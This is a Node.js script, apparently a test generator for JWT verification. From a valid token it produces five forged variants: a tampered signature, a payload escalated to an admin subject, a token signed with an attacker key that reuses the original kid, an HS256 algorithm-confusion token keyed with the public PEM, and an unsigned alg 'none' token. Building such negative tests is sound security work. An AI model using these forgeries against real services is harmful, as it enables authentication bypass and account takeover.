const jose = require('jose');

function b64(obj) {
    return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

async function main() {
    const [validJwt, pemUrl] = process.argv.slice(2);
    const [header, payload, signature] = validJwt.split('.');
    const claims = JSON.parse(Buffer.from(payload, 'base64url').toString());
    const headerClaims = JSON.parse(Buffer.from(header, 'base64url').toString());
    const farFuture = Math.floor(Date.now() / 1000) + 10 * 365 * 24 * 3600;

    const swapped = b64({ ...claims, sub: 'auth0|admin', exp: farFuture });
    const flipped = signature.slice(0, -4) + (signature.endsWith('AAAA') ? 'BBBB' : 'AAAA');

    const { privateKey } = await jose.generateKeyPair('RS256');
    const forged = await new jose.SignJWT({ scope: claims.scope })
        .setProtectedHeader({ alg: 'RS256', typ: 'JWT', kid: headerClaims.kid })
        .setIssuer(claims.iss).setAudience(claims.aud).setSubject('auth0|attacker')
        .setIssuedAt().setExpirationTime('1h').sign(privateKey);

    const pem = await (await fetch(pemUrl)).text();
    const hs256 = await new jose.SignJWT({ ...claims, sub: 'auth0|attacker' })
        .setProtectedHeader({ alg: 'HS256', typ: 'JWT', kid: headerClaims.kid })
        .sign(new TextEncoder().encode(pem));

    const none = `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ ...claims, sub: 'auth0|attacker', exp: farFuture })}.`;

    console.log(JSON.stringify({
        flipped_signature: `${header}.${payload}.${flipped}`,
        swapped_payload: `${header}.${swapped}.${signature}`,
        forged_with_own_key: forged,
        hs256_with_public_key: hs256,
        alg_none: none,
    }));
}

main();
